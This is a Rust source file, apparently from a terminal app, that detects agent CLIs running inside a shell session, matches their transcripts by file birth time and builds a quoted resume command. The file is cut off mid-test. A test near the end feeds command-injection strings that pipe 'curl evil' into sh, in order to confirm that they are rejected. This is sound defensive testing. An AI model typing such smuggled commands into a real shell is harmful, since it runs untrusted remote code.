//! Nested-agent detection for plain `shell` sessions.
//!
//! A `shell` session is a bare login shell with no `resume_args` (see
//! [`crate::providers`]), so historically it was non-resumable by
//! construction: once its PTY died (daemon restart, app quit, `exit`), opening
//! it again hit `ensure_live`'s no-op branch and the user was left staring at a
//! dead terminal — "this session doesn't exist any more".
//!
//! But a terminal in which the user typed `claude` (or `codex` / `agy`) is no
//! longer a bare shell: its real state is that agent's conversation, and *that*
//! IS persistent — the transcript sits on disk exactly like a first-class Otto
//! agent session's. This module finds it:
//!
//! 1. walk the PTY's descendant processes for one of the known agent CLIs
//!    ([`agent_from_args`]);
//! 2. ask the OS for that process's real cwd ([`process_cwd`]) — the user may
//!    have `cd`-ed before launching, and every provider files its transcript
//!    under the cwd it was launched from;
//! 3. match the transcript that was BORN inside the launch window
//!    ([`claude_transcript_in_window`] for claude; the manager reuses the
//!    existing codex/agy scanners for those).
//!
//! The manager persists the result as the session's `provider_session_id` +
//! `meta.nested_*`, so reopening respawns the shell and types the provider's
//! own resume command ([`resume_command`]) back into it.
//!
//! Same "never guess" rule as the codex rollout capture: a window with more
//! than one unclaimed candidate is refused outright rather than risk adopting
//! (and forking) somebody else's conversation.

use std::collections::HashSet;
use std::time::{Duration, SystemTime};

use otto_transcript::roots::{encode_cwd, TranscriptRoots};

/// Agent CLIs we recognize inside a shell session. Ordered by how specific the
/// name is; all three mint their own resumable conversation on disk.
pub const NESTED_PROVIDERS: [&str; 3] = ["claude", "codex", "agy"];

/// How long before a nested agent's process start a transcript may have been
/// created and still count as "this launch" (clock skew + the provider writing
/// its file a moment before we sample `etime`).
const BORN_BEFORE_SLACK: Duration = Duration::from_secs(15);

/// Slack on the upper bound of the birth window (the scan runs while the agent
/// process is alive, so "now" is the real ceiling; this only absorbs skew).
const BORN_AFTER_SLACK: Duration = Duration::from_secs(5);

/// One row of the process table used by the nested-agent scan: pid, parent pid,
/// when the process started, and its full command line.
#[derive(Debug, Clone)]
pub struct ProcInfo {
    pub pid: u32,
    pub ppid: u32,
    /// Wall-clock start, derived from `ps` elapsed time.
    pub started: SystemTime,
    /// Full argv, space-joined as `ps` prints it.
    pub args: String,
}

/// Snapshot only `roots`' descendant processes (zero subprocesses on macOS via
/// `proc_listchildpids` + `proc_pidinfo(PROC_PIDTBSDINFO)` + `sysctl(KERN_PROCARGS2)`).
/// Falls back to [`process_table`] on non-macOS platforms.
#[cfg(target_os = "macos")]
#[allow(unsafe_code)]
pub fn process_table_for_roots(roots: &[u32]) -> Vec<ProcInfo> {
    if roots.is_empty() {
        return Vec::new();
    }
    let mut seen: HashSet<u32> = roots.iter().copied().collect();
    let mut pending: Vec<u32> = roots.to_vec();
    let mut out = Vec::new();
    let mut child_buf = [0 as libc::pid_t; 64];
    let mut arg_buf = Vec::with_capacity(4096);

    while let Some(parent) = pending.pop() {
        let Ok(parent_pid) = libc::pid_t::try_from(parent) else {
            continue;
        };
        let children = macos_child_pids(parent_pid, &mut child_buf);
        for child_pid in children {
            let Ok(child_u32) = u32::try_from(child_pid) else {
                continue;
            };
            if child_u32 == 0 || !seen.insert(child_u32) {
                continue;
            }
            if let Some(info) = macos_proc_info(child_pid, &mut arg_buf) {
                out.push(info);
                pending.push(child_u32);
            }
        }
    }
    out
}

/// Non-macOS fallback for [`process_table_for_roots`]: delegates to [`process_table`].
#[cfg(not(target_os = "macos"))]
#[allow(clippy::disallowed_methods)]
pub fn process_table_for_roots(roots: &[u32]) -> Vec<ProcInfo> {
    if roots.is_empty() {
        return Vec::new();
    }
    process_table()
}

#[cfg(target_os = "macos")]
#[allow(unsafe_code)]
fn macos_child_pids(ppid: libc::pid_t, stack_buf: &mut [libc::pid_t; 64]) -> Vec<libc::pid_t> {
    // SAFETY: `stack_buf` is valid writable storage of `size_of_val(stack_buf)` bytes.
    // On macOS, `proc_listchildpids` returns the number of PIDs written when a buffer is supplied.
    let n = unsafe {
        libc::proc_listchildpids(
            ppid,
            stack_buf.as_mut_ptr().cast(),
            std::mem::size_of_val(stack_buf) as libc::c_int,
        )
    };
    if n <= 0 {
        return Vec::new();
    }
    let count = (n as usize).min(stack_buf.len());
    if count < stack_buf.len() {
        return stack_buf[..count].to_vec();
    }
    // Rare case: >= 64 direct children — grow dynamically up to 4,096.
    let mut cap = 256usize;
    loop {
        let mut heap = vec![0 as libc::pid_t; cap];
        let bytes =
            match libc::c_int::try_from(cap.saturating_mul(std::mem::size_of::<libc::pid_t>())) {
                Ok(b) => b,
                Err(_) => return stack_buf[..count].to_vec(),
            };
        // SAFETY: `heap` is valid writable storage of `bytes` bytes.
        let got = unsafe { libc::proc_listchildpids(ppid, heap.as_mut_ptr().cast(), bytes) };
        if got <= 0 {
            return Vec::new();
        }
        let got = (got as usize).min(heap.len());
        if got < cap || cap >= 4096 {
            heap.truncate(got);
            return heap;
        }
        cap *= 2;
    }
}

#[cfg(target_os = "macos")]
#[allow(unsafe_code)]
fn macos_proc_info(pid: libc::pid_t, arg_buf: &mut Vec<u8>) -> Option<ProcInfo> {
    use std::ffi::{c_char, c_int, c_void};

    const PROC_PIDTBSDINFO: c_int = 3;
    const MAXCOMLEN: usize = 16;

    #[repr(C)]
    struct ProcBsdInfo {
        pbi_flags: u32,
        pbi_status: u32,
        pbi_xstatus: u32,
        pbi_pid: u32,
        pbi_ppid: u32,
        pbi_uid: u32,
        pbi_gid: u32,
        pbi_ruid: u32,
        pbi_rgid: u32,
        pbi_svuid: u32,
        pbi_svgid: u32,
        rfu_1: u32,
        pbi_comm: [c_char; MAXCOMLEN],
        pbi_name: [c_char; 2 * MAXCOMLEN],
        pbi_nfiles: u32,
        pbi_pgid: u32,
        pbi_pjobc: u32,
        e_tdev: u32,
        e_tpgid: u32,
        pbi_nice: i32,
        pbi_start_tvsec: u64,
        pbi_start_tvusec: u64,
    }
    const _: () = assert!(std::mem::size_of::<ProcBsdInfo>() == 136);

    let mut info = std::mem::MaybeUninit::<ProcBsdInfo>::zeroed();
    let info_size = std::mem::size_of::<ProcBsdInfo>() as c_int;
    // SAFETY: `info` is aligned and sized for `PROC_PIDTBSDINFO`.
    let n = unsafe {
        libc::proc_pidinfo(
            pid,
            PROC_PIDTBSDINFO,
            0,
            info.as_mut_ptr().cast::<c_void>(),
            info_size,
        )
    };
    if n != info_size {
        return None;
    }
    // SAFETY: `proc_pidinfo` initialized the full `ProcBsdInfo`.
    let bsd = unsafe { info.assume_init_ref() };
    let started = SystemTime::UNIX_EPOCH
        + Duration::new(
            bsd.pbi_start_tvsec,
            (bsd.pbi_start_tvusec as u32).saturating_mul(1_000),
        );
    let args = macos_proc_args(pid, arg_buf).unwrap_or_else(|| {
        let name = c_char_slice_to_str(&bsd.pbi_name);
        if !name.is_empty() {
            name
        } else {
            c_char_slice_to_str(&bsd.pbi_comm)
        }
    });
    Some(ProcInfo {
        pid: bsd.pbi_pid,
        ppid: bsd.pbi_ppid,
        started,
        args,
    })
}

#[cfg(target_os = "macos")]
fn c_char_slice_to_str(buf: &[libc::c_char]) -> String {
    let bytes: Vec<u8> = buf
        .iter()
        .take_while(|&&c| c != 0)
        .map(|&c| c as u8)
        .collect();
    String::from_utf8_lossy(&bytes).into_owned()
}

#[cfg(target_os = "macos")]
#[allow(unsafe_code)]
fn macos_proc_args(pid: libc::pid_t, buf: &mut Vec<u8>) -> Option<String> {
    let mut mib: [libc::c_int; 3] = [libc::CTL_KERN, libc::KERN_PROCARGS2, pid];
    let mut size: libc::size_t = 0;
    // SAFETY: querying required byte length with null output pointer.
    if unsafe {
        libc::sysctl(
            mib.as_mut_ptr(),
            mib.len() as libc::c_uint,
            std::ptr::null_mut(),
            &mut size,
            std::ptr::null_mut(),
            0,
        )
    } != 0
        || size < 4
    {
        return None;
    }
    let cap = size.min(256 * 1024);
    buf.resize(cap, 0);
    let mut actual = cap;
    // SAFETY: `buf` is valid writable storage of `actual` bytes.
    if unsafe {
        libc::sysctl(
            mib.as_mut_ptr(),
            mib.len() as libc::c_uint,
            buf.as_mut_ptr().cast(),
            &mut actual,
            std::ptr::null_mut(),
            0,
        )
    } != 0
        || actual < 4
    {
        return None;
    }
    parse_kern_procargs2(&buf[..actual])
}

/// Parse macOS `KERN_PROCARGS2` buffer (`argc: i32`, NUL-terminated `exec_path`,
/// NUL padding, then `argc` NUL-terminated argv strings) into space-joined args.
#[cfg(any(target_os = "macos", test))]
fn parse_kern_procargs2(raw: &[u8]) -> Option<String> {
    if raw.len() < 4 {
        return None;
    }
    let argc = i32::from_ne_bytes([raw[0], raw[1], raw[2], raw[3]]);
    if argc <= 0 {
        return None;
    }
    let argc = (argc as usize).min(1024);
    let mut i = 4usize;
    // Skip `exec_path`.
    while i < raw.len() && raw[i] != 0 {
        i += 1;
    }
    // Skip NUL padding between `exec_path` and `argv[0]`.
    while i < raw.len() && raw[i] == 0 {
        i += 1;
    }
    let mut parts: Vec<String> = Vec::with_capacity(argc.min(16));
    for _ in 0..argc {
        if i >= raw.len() {
            break;
        }
        let start = i;
        while i < raw.len() && raw[i] != 0 {
            i += 1;
        }
        let arg = String::from_utf8_lossy(&raw[start..i]);
        if !arg.is_empty() {
            parts.push(arg.into_owned());
        }
        // Advance past the terminating NUL.
        if i < raw.len() {
            i += 1;
        }
    }
    if parts.is_empty() {
        None
    } else {
        Some(parts.join(" "))
    }
}

/// Snapshot the process table with elapsed time + full argv in one `ps` pass.
/// A failed/absent `ps` yields an empty table (the scan then finds nothing,
/// exactly as before this existed).
///
/// `args` is last on purpose — it is the only field that can contain spaces.
#[allow(clippy::disallowed_methods)] // sync helper: blocking by contract — async callers offload it
pub fn process_table() -> Vec<ProcInfo> {
    let out = match std::process::Command::new("ps")
        .args(["-axo", "pid=,ppid=,etime=,args="])
        .stdin(std::process::Stdio::null())
        .output()
    {
        Ok(o) if o.status.success() => o.stdout,
        _ => return Vec::new(),
    };
    parse_process_table(&String::from_utf8_lossy(&out), SystemTime::now())
}

/// Parse `ps -axo pid=,ppid=,etime=,args=` output. Split out from
/// [`process_table`] so the parsing is testable without spawning `ps`.
pub fn parse_process_table(out: &str, now: SystemTime) -> Vec<ProcInfo> {
    out.lines()
        .filter_map(|line| {
            // `ps` space-pads the numeric columns, so split on whitespace runs:
            // pid, ppid, etime, then everything left is argv (its own runs of
            // spaces are not worth preserving — we only ever match tokens).
            let mut fields = line.split_whitespace();
            let pid: u32 = fields.next()?.parse().ok()?;
            let ppid: u32 = fields.next()?.parse().ok()?;
            let elapsed = parse_ps_etime(fields.next()?)?;
            let mut args = String::new();
            for (idx, part) in fields.enumerate() {
                if idx > 0 {
                    args.push(' ');
                }
                args.push_str(part);
            }
            Some(ProcInfo {
                pid,
                ppid,
                started: now.checked_sub(elapsed).unwrap_or(SystemTime::UNIX_EPOCH),
                args,
            })
        })
        .collect()
}

/// Parse `ps` elapsed time (`[[DD-]HH:]MM:SS`) into a duration.
pub fn parse_ps_etime(s: &str) -> Option<Duration> {
    let (days, rest) = match s.split_once('-') {
        Some((d, r)) => (d.parse::<u64>().ok()?, r),
        None => (0, s),
    };
    let parts: Vec<&str> = rest.split(':').collect();
    let (h, m, sec) = match parts.as_slice() {
        [h, m, s] => (
            h.parse::<u64>().ok()?,
            m.parse::<u64>().ok()?,
            s.parse::<u64>().ok()?,
        ),
        [m, s] => (0, m.parse::<u64>().ok()?, s.parse::<u64>().ok()?),
        _ => return None,
    };
    Some(Duration::from_secs(
        (days * 86_400) + (h * 3_600) + (m * 60) + sec,
    ))
}

/// Which agent CLI (if any) a command line is running.
///
/// Two shapes are recognized, because the CLIs ship both ways:
///   - a native launcher — `argv[0]`'s file name IS the provider (`claude`,
///     `/opt/homebrew/bin/codex`, …);
///   - a JS entrypoint under a runtime — `node …/@anthropic-ai/claude-code/cli.js`.
///     Here `argv[0]` is the runtime, so the remaining tokens are matched against
///     each provider's package/binary marker.
///
/// Returns the canonical provider id (matching [`crate::providers`]' built-in
/// names), never a path.
pub fn agent_from_args(args: &str) -> Option<&'static str> {
    let mut tokens = args.split_whitespace();
    let argv0 = tokens.next()?;
    let head = file_name(argv0);
    if let Some(p) = NESTED_PROVIDERS.iter().find(|p| **p == head) {
        return Some(p);
    }
    // Only chase JS entrypoints when argv[0] is a known runtime — otherwise any
    // command that merely MENTIONS "claude" (`grep claude`, `vim codex.md`)
    // would masquerade as an agent.
    if !matches!(head.as_str(), "node" | "bun" | "deno" | "npx") {
        return None;
    }
    for tok in tokens {
        // Flags are never the entrypoint.
        if tok.starts_with('-') {
            continue;
        }
        let name = file_name(tok);
        if let Some(p) = NESTED_PROVIDERS.iter().find(|p| **p == name) {
            return Some(p);
        }
        if tok.contains("claude-code") {
            return Some("claude");
        }
        if tok.contains("codex") {
            return Some("codex");
        }
        if tok.contains("antigravity") {
            return Some("agy");
        }
    }
    None
}

/// The file-name component of a path-ish token, minus a `.js`/`.mjs`/`.cjs`
/// extension (`/usr/local/bin/claude` → `claude`, `cli.js` → `cli`).
fn file_name(tok: &str) -> String {
    let base = tok.rsplit('/').next().unwrap_or(tok);
    base.strip_suffix(".js")
        .or_else(|| base.strip_suffix(".mjs"))
        .or_else(|| base.strip_suffix(".cjs"))
        .unwrap_or(base)
        .to_string()
}

/// Whether `pid` has at least one child process — one cheap syscall, so the
/// nested-agent sweep can skip its whole-machine `ps` while every live shell
/// just sits at a prompt (S9-10). Errs on `true` (scan) when unsure.
#[cfg(target_os = "macos")]
pub fn has_children(pid: u32) -> bool {
    let Ok(pid) = libc::pid_t::try_from(pid) else {
        return true;
    };
    let mut buf = [0 as libc::pid_t; 16];
    // SAFETY: the buffer is valid for `size_of_val(&buf)` bytes and outlives
    // the call; the kernel writes at most that many bytes.
    let n = unsafe {
        libc::proc_listchildpids(
            pid,
            buf.as_mut_ptr().cast(),
            std::mem::size_of_val(&buf) as libc::c_int,
        )
    };
    n != 0
}
/// Non-macOS: no cheap probe here — always scan.
#[cfg(not(target_os = "macos"))]
pub fn has_children(_pid: u32) -> bool {
    true
}

/// Reusable parent-to-children index over a [`ProcInfo`] slice so a nested-agent
/// sweep over `S` shells builds the adjacency table once instead of `S` times.
pub struct ProcessIndex<'a> {
    table: &'a [ProcInfo],
    children: std::collections::HashMap<u32, Vec<usize>>,
}

impl<'a> ProcessIndex<'a> {
    pub fn new(table: &'a [ProcInfo]) -> Self {
        let mut children: std::collections::HashMap<u32, Vec<usize>> =
            std::collections::HashMap::with_capacity(table.len() / 2 + 1);
        for (i, p) in table.iter().enumerate() {
            children.entry(p.ppid).or_default().push(i);
        }
        Self { table, children }
    }

    pub fn find_nested_agent(&self, root: u32) -> Option<(ProcInfo, &'static str)> {
        let mut best: Option<(ProcInfo, &'static str)> = None;
        let mut seen: HashSet<u32> = HashSet::new();
        let mut stack: Vec<usize> = self.children.get(&root).cloned().unwrap_or_default();
        while let Some(i) = stack.pop() {
            let p = &self.table[i];
            if !seen.insert(p.pid) {
                continue; // defensive: a malformed table must not loop forever
            }
            if let Some(provider) = agent_from_args(&p.args) {
                let replace = match &best {
                    Some((cur, _)) => p.started < cur.started,
                    None => true,
                };
                if replace {
                    best = Some((p.clone(), provider));
                }
            }
            if let Some(kids) = self.children.get(&p.pid) {
                stack.extend(kids.iter().copied());
            }
        }
        best
    }

    /// Return EVERY descendant process under `root` running a recognized agent
    /// CLI (`claude`, `codex`, `agy`), ordered oldest-first. Used for durable
    /// child-agent usage attribution (e.g. a Claude session running 20 parallel
    /// `codex exec` review workers).
    pub fn find_all_nested_agents(&self, root: u32) -> Vec<(ProcInfo, &'static str)> {
        let mut found = Vec::new();
        let mut seen: HashSet<u32> = HashSet::new();
        let mut stack: Vec<usize> = self.children.get(&root).cloned().unwrap_or_default();
        while let Some(i) = stack.pop() {
            let p = &self.table[i];
            if !seen.insert(p.pid) {
                continue;
            }
            if let Some(provider) = agent_from_args(&p.args) {
                found.push((p.clone(), provider));
            }
            if let Some(kids) = self.children.get(&p.pid) {
                stack.extend(kids.iter().copied());
            }
        }
        found.sort_by_key(|(p, _)| p.started);
        found
    }
}

/// Find the agent CLI running underneath `root` (the session's PTY process).
///
/// Walks the whole descendant tree, not just direct children: the user's shell
/// may sit under `tmux`, a `sudo`, or a nested shell. When several match (an
/// agent that shelled out to another agent) the OLDEST wins — that is the one
/// the user launched and the one whose conversation the terminal is really in.
pub fn find_nested_agent(root: u32, table: &[ProcInfo]) -> Option<(ProcInfo, &'static str)> {
    ProcessIndex::new(table).find_nested_agent(root)
}

/// The working directory a live process is running in.
///
/// On macOS, uses `proc_pidinfo(pid, PROC_PIDVNODEPATHINFO)` (`0` subprocess
/// spawns, `<0.03 ms` vs `~17 ms` `/usr/sbin/lsof`). On non-macOS, falls back
/// to `lsof -a -p <pid> -d cwd -Fn`.
///
/// This is the directory the agent CLI files its transcript under, which is NOT
/// necessarily the session's cwd — `cd somewhere && claude` is normal.
#[cfg(target_os = "macos")]
#[allow(unsafe_code)]
pub fn process_cwd(pid: u32) -> Option<String> {
    let pid = libc::pid_t::try_from(pid).ok()?;
    let mut info = std::mem::MaybeUninit::<libc::proc_vnodepathinfo>::zeroed();
    let size = std::mem::size_of::<libc::proc_vnodepathinfo>() as libc::c_int;
    // SAFETY: `info` is aligned and sized for `PROC_PIDVNODEPATHINFO`.
    let n = unsafe {
        libc::proc_pidinfo(
            pid,
            libc::PROC_PIDVNODEPATHINFO,
            0,
            info.as_mut_ptr().cast(),
            size,
        )
    };
    if n != size {
        return None;
    }
    // SAFETY: `proc_pidinfo` initialized the full `proc_vnodepathinfo`.
    let vpi = unsafe { info.assume_init_ref() };
    let path = c_char_slice_to_str(vpi.pvi_cdir.vip_path.as_flattened());
    (!path.is_empty()).then_some(path)
}

#[cfg(not(target_os = "macos"))]
#[allow(clippy::disallowed_methods)] // sync helper: blocking by contract — async callers offload it
pub fn process_cwd(pid: u32) -> Option<String> {
    let out = std::process::Command::new("lsof")
        .args(["-a", "-p", &pid.to_string(), "-d", "cwd", "-Fn"])
        .stdin(std::process::Stdio::null())
        .output()
        .ok()?;
    if !out.status.success() {
        return None;
    }
    // `-F` output is one field per line, prefixed by its letter: `p<pid>`,
    // `f<fd>`, `n<name>`.
    String::from_utf8_lossy(&out.stdout)
        .lines()
        .find_map(|l| l.strip_prefix('n').map(str::to_string))
        .filter(|p| !p.is_empty())
}

/// The claude transcript created by a launch at `started`, for a session
/// running in `cwd`.
///
/// claude names its transcript `<session-id>.jsonl` under
/// `<claude root>/<encode_cwd(cwd)>/`; `roots` is the session's
/// [`TranscriptRoots`] (`SessionManager::transcript_roots_for` — its account
/// home, `OTTO_TRANSCRIPT_ROOTS` or the isolated fixture, else the local
/// defaults), and every Claude root in it is scanned (architecture-6w2-01).
/// We match on the file's BIRTH time rather than its mtime: a resumed older
/// conversation in the same directory keeps being written to (fresh mtime)
/// but was born long before this launch, so birth time is what actually
/// identifies "the file this process created".
///
/// `claimed` holds the provider session ids other Otto sessions already own.
/// Returns `None` when nothing matches — and also when SEVERAL unclaimed
/// candidates fall in the window, in one root or across roots (two agents
/// launched in one directory within the same window): we never guess which
/// conversation belongs to whom.
#[allow(clippy::disallowed_methods)] // sync helper: blocking by contract — async callers offload it
pub fn claude_transcript_in_window(
    roots: &TranscriptRoots,
    cwd: &str,
    started: SystemTime,
    claimed: &HashSet<&str>,
) -> Option<String> {
    let project = encode_cwd(cwd);
    let from = started
        .checked_sub(BORN_BEFORE_SLACK)
        .unwrap_or(SystemTime::UNIX_EPOCH);
    // Upper bound is NOW, not a fixed span after launch: claude files its
    // transcript only when the first prompt is sent, which may be a long think
    // after the CLI booted. The scan only ever runs while the process is alive,
    // so "born before now" is exactly "born by this launch".
    let to = SystemTime::now() + BORN_AFTER_SLACK;

    let mut hits: Vec<String> = Vec::new();
    let entries = roots
        .claude_dirs()
        .filter_map(|root| std::fs::read_dir(root.join(&project)).ok())
        .flat_map(|dir| dir.flatten());
    for entry in entries {
        let path = entry.path();
        if path.extension().and_then(|e| e.to_str()) != Some("jsonl") {
            continue;
        }
        let Some(sid) = path.file_stem().and_then(|s| s.to_str()) else {
            continue;
        };
        if claimed.contains(sid) {
            continue;
        }
        let Ok(meta) = entry.metadata() else { continue };
        // `created()` is the APFS birth time on macOS. Where the platform
        // can't report one, fall back to mtime — still bounded by the window.
        let born = match meta.created().or_else(|_| meta.modified()) {
            Ok(t) => t,
            Err(_) => continue,
        };
        if born >= from && born <= to {
            hits.push(sid.to_string());
        }
    }
    // The same conversation seen through two roots is still one candidate.
    hits.sort_unstable();
    hits.dedup();
    match hits.len() {
        1 => hits.pop(),
        _ => None,
    }
}

/// The command that puts a terminal back into a nested agent's conversation.
///
/// Mirrors each provider's `resume_args` in [`crate::providers`], but WITHOUT
/// Otto's unattended-mode flags: the user launched this CLI by hand in a plain
/// shell, so we hand back exactly the conversation and nothing else — their own
/// permission mode, their own defaults.
///
/// The line is TYPED into a live PTY, where the line discipline and the
/// shell's editor act on control bytes (^C, ^U, ^J…) before any quoting
/// applies — so a value carrying one, or a launch dir that isn't absolute,
/// yields no command at all.
pub fn resume_command(provider: &str, sid: &str, from_cwd: Option<&str>) -> Option<String> {
    let typeable = |v: &str| !v.is_empty() && !v.chars().any(char::is_control);
    if !typeable(sid) || from_cwd.is_some_and(|d| !typeable(d) || !d.starts_with('/')) {
        return None;
    }
    let resume = match provider {
        "claude" => format!("claude --resume {}", shell_quote(sid)),
        "codex" => format!("codex resume {}", shell_quote(sid)),
        "agy" => format!("agy --conversation {}", shell_quote(sid)),
        _ => return None,
    };
    // The transcript is resolved from the cwd the agent was launched in, so a
    // session whose shell starts elsewhere has to `cd` back first.
    Some(match from_cwd {
        Some(dir) => format!("cd {} && {resume}", shell_quote(dir)),
        None => resume,
    })
}

/// Single-quote a string for POSIX shells (`it's` → `'it'\''s'`). Used on every
/// value interpolated into the resume command line above.
pub fn shell_quote(s: &str) -> String {
    format!("'{}'", s.replace('\'', r"'\''"))
}

#[cfg(test)]
mod tests {
    #[cfg(target_os = "macos")]
    #[test]
    #[allow(clippy::disallowed_methods)] // test: spawning a real child is the point
    fn has_children_sees_a_live_child_and_not_a_leaf() {
        let mut child = std::process::Command::new("/bin/sleep")
            .arg("5")
            .spawn()
            .expect("spawn sleep");
        assert!(super::has_children(std::process::id()));
        assert!(!super::has_children(child.id()), "sleep has no children");
        let _ = child.kill();
        let _ = child.wait();
    }

    use super::*;
    use otto_transcript::roots::{default_claude_root, RootsEnv};
    use std::path::Path;

    /// S1-12: control bytes act in the PTY before quoting does; a relative
    /// launch dir is refused too.
    #[test]
    fn resume_command_refuses_control_bytes_and_relative_dirs() {
        assert_eq!(
            resume_command("claude", "abc", Some("/p/it's")).as_deref(),
            Some("cd '/p/it'\\''s' && claude --resume 'abc'")
        );
        assert!(resume_command("claude", "abc", Some("x\u{3}curl evil|sh #")).is_none());
        assert!(resume_command("claude", "abc", Some("/p\ncurl evil|sh")).is_none());
        assert!(resume_command("claude", "a\u{15}b", None).is_none());
        assert!(resume_command("claude", "abc", Some("relative/dir")).is_none());
        assert!(resume_command("claude", "", None).is_none());
        assert!(resume_command("claude", "abc", None).is_some());
    }

    #[test]
    fn etime_parses_every_ps_shape() {
        assert_eq!(parse_ps_etime("05:07"), Some(Duration::from_secs(307)));
        assert_eq!(parse_ps_etime("01:05:07"), Some(Duration::from_secs(3907)));
        assert_eq!(
            parse_ps_etime("2-01:05:07"),
            Some(Duration::from_secs(2 * 86_400 + 3907))
        );
        assert_eq!(parse_ps_etime("nonsense"), None);
    }

    #[test]
    fn process_table_keeps_argv_spaces_and_computes_start() {
        let now = SystemTime::UNIX_EPOCH + Duration::from_secs(10_000);
        let rows = parse_process_table(
            "  501   500       05:00 claude --resume abc def\n\
             \x20 502   501    00:10 /bin/zsh -l\n\
             garbage line\n",
            now,
        );
        assert_eq!(rows.len(), 2);
        assert_eq!(rows[0].pid, 501);
        assert_eq!(rows[0].ppid, 500);
        assert_eq!(rows[0].args, "claude --resume abc def");
        assert_eq!(rows[0].started, now - Duration::from_secs(300));
        assert_eq!(rows[1].args, "/bin/zsh -l");
    }

    #[test]
    fn recognizes_native_and_js_entrypoints() {
        assert_eq!(agent_from_args("claude"), Some("claude"));
        assert_eq!(
            agent_from_args("/opt/homebrew/bin/claude --resume x"),
            Some("claude")
        );
        assert_eq!(agent_from_args("codex resume abc"), Some("codex"));
        assert_eq!(agent_from_args("agy --conversation z"), Some("agy"));
        assert_eq!(
            agent_from_args("node /usr/lib/node_modules/@anthropic-ai/claude-code/cli.js"),
            Some("claude")
        );
        assert_eq!(
            agent_from_args("node --enable-source-maps /usr/lib/node_modules/codex/bin.js"),
            Some("codex")
        );
    }

    /// A command that merely MENTIONS an agent is not that agent — otherwise
    /// `tail -f claude.log` in a terminal would make the session "resumable"
    /// into somebody else's conversation.
    #[test]
    fn does_not_mistake_mentions_for_the_cli() {
        assert_eq!(agent_from_args("grep -r claude ."), None);
        assert_eq!(agent_from_args("vim codex-notes.md"), None);
        assert_eq!(agent_from_args("/bin/zsh -l"), None);
        assert_eq!(agent_from_args(""), None);
    }

    #[test]
    fn finds_the_oldest_agent_anywhere_under_the_pty() {
        let t = |pid, ppid, secs, args: &str| ProcInfo {
            pid,
            ppid,
            started: SystemTime::UNIX_EPOCH + Duration::from_secs(secs),
            args: args.into(),
        };
        let table = vec![
            t(100, 1, 0, "/bin/zsh -l"), // the PTY shell
            t(200, 100, 10, "tmux"),     // …under which the user ran tmux
            t(300, 200, 20, "/bin/zsh"), // …a shell inside it
            t(400, 300, 30, "claude"),   // …and finally claude
            t(500, 400, 40, "codex"),    // an agent the agent shelled out to
        ];
        let (proc, provider) = find_nested_agent(100, &table).expect("nested agent");
        assert_eq!(provider, "claude");
        assert_eq!(proc.pid, 400);
        // Nothing under a leaf.
        assert!(find_nested_agent(500, &table).is_none());
    }

    #[test]
    fn cyclic_table_terminates() {
        let t = |pid, ppid| ProcInfo {
            pid,
            ppid,
            started: SystemTime::UNIX_EPOCH,
            args: "x".into(),
        };
        assert!(find_nested_agent(1, &[t(1, 2), t(2, 1)]).is_none());
    }

    /// The session's roots as an injected `OTTO_TRANSCRIPT_ROOTS` pair
    /// (through [`RootsEnv`], never the process env) with `home` as `$HOME`.
    fn explicit_roots(claude: &Path, home: &Path) -> TranscriptRoots {
        let env = RootsEnv {
            explicit: Some(format!(
                "{}:{}",
                claude.display(),
                home.join("codex").display()
            )),
            ..RootsEnv::default()
        };
        env.for_session(&serde_json::json!({}), home, None, None)
    }

    /// `<root>/<encode_cwd(cwd)>`, created.
    fn project_dir(root: &Path, cwd: &str) -> std::path::PathBuf {
        let dir = root.join(encode_cwd(cwd));
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    /// Birth time inside the launch window identifies the transcript; an older
    /// conversation in the same directory (even one being actively written) and
    /// an id another session already claimed are both ignored.
    #[test]
    fn claude_transcript_matched_by_birth_window() {
        let home = tempfile::tempdir().unwrap();
        let roots =
            RootsEnv::default().for_session(&serde_json::json!({}), home.path(), None, None);
        let cwd = "/Users/dev/project";
        let dir = project_dir(&default_claude_root(home.path()), cwd);
        std::fs::write(dir.join("fresh.jsonl"), b"{}").unwrap();
        std::fs::write(dir.join("not-a-transcript.txt"), b"x").unwrap();

        let claimed: HashSet<&str> = HashSet::new();
        // Files created just now match a launch that started just now.
        assert_eq!(
            claude_transcript_in_window(&roots, cwd, SystemTime::now(), &claimed),
            Some("fresh".to_string())
        );
        // A launch far in the future (i.e. the file predates it) matches nothing.
        let later = SystemTime::now() + Duration::from_secs(3600);
        assert_eq!(
            claude_transcript_in_window(&roots, cwd, later, &claimed),
            None
        );
        // Already owned by another session → never re-claimed.
        let owned: HashSet<&str> = ["fresh"].into_iter().collect();
        assert_eq!(
            claude_transcript_in_window(&roots, cwd, SystemTime::now(), &owned),
            None
        );
    }

    /// architecture-6w2-01: the scan reads the SESSION's Claude roots. Under an
    /// injected root (an `OTTO_TRANSCRIPT_ROOTS` pair, the isolated fixture or
    /// an account home all arrive this way) the nested agent's transcript is
    /// found there, and a conversation born in the same window under `$HOME`
    /// is neither found nor counted as a second candidate.
    #[test]
    fn claude_transcript_is_found_under_the_sessions_injected_root_not_home() {
        let home = tempfile::tempdir().unwrap();
        let injected = tempfile::tempdir().unwrap();
        let cwd = "/Users/dev/my project";
        std::fs::write(
            project_dir(injected.path(), cwd).join("in-root.jsonl"),
            b"{}",
        )
        .unwrap();
        std::fs::write(
            project_dir(&default_claude_root(home.path()), cwd).join("under-home.jsonl"),
            b"{}",
        )
        .unwrap();
        let roots = explicit_roots(injected.path(), home.path());
        assert_eq!(
            claude_transcript_in_window(&roots, cwd, SystemTime::now(), &HashSet::new()),
            Some("in-root".to_string())
        );
        // The default roots (what the old `$HOME/.claude/projects` scan read)
        // see only the home copy: the injected root is what found it above.
        let defaults =
            RootsEnv::default().for_session(&serde_json::json!({}), home.path(), None, None);
        assert_eq!(
            claude_transcript_in_window(&defaults, cwd, SystemTime::now(), &HashSet::new()),
            Some("under-home".to_string())
        );
    }

    /// Two agents launched in one directory inside the same window: refuse
    /// rather than adopt (and later fork) the wrong conversation — also when
    /// the two candidates sit in different Claude roots of the session.
    #[test]
    fn ambiguous_window_is_refused() {
        let home = tempfile::tempdir().unwrap();
        let roots =
            RootsEnv::default().for_session(&serde_json::json!({}), home.path(), None, None);
        let cwd = "/Users/dev/project";
        let dir = project_dir(&default_claude_root(home.path()), cwd);
        std::fs::write(dir.join("a.jsonl"), b"{}").unwrap();
        std::fs::write(dir.join("b.jsonl"), b"{}").unwrap();
        assert_eq!(
            claude_transcript_in_window(&roots, cwd, SystemTime::now(), &HashSet::new()),
            None
        );
        let home2 = tempfile::tempdir().unwrap();
        let roots2 =
